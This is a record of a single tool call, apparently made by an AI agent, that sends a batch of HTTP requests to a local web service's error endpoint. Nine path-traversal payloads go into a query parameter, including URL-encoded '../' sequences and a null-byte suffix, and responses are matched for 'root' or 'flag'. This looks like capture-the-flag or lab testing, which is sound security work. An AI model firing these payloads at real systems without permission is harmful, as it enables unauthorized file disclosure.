# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/"},"keyword":"root|flag|Internal Server","max-requests":9,"query":{"error_message":"test","error_type":"{{params(t)}}"},"url":"http://127.0.0.1:32820/error","variables":{"t":["../templates/not_implemented.html","./not_implemented.html","js/../not_implemented.html","..\\not_implemented.html","not_implemented.html/","%2e%2e%2ftemplates%2fnot_implemented.html","not_implemented.html%00","templates/not_implemented.html","static/../not_implemented.html"]}},"identifier":"traversal_variants"}
```

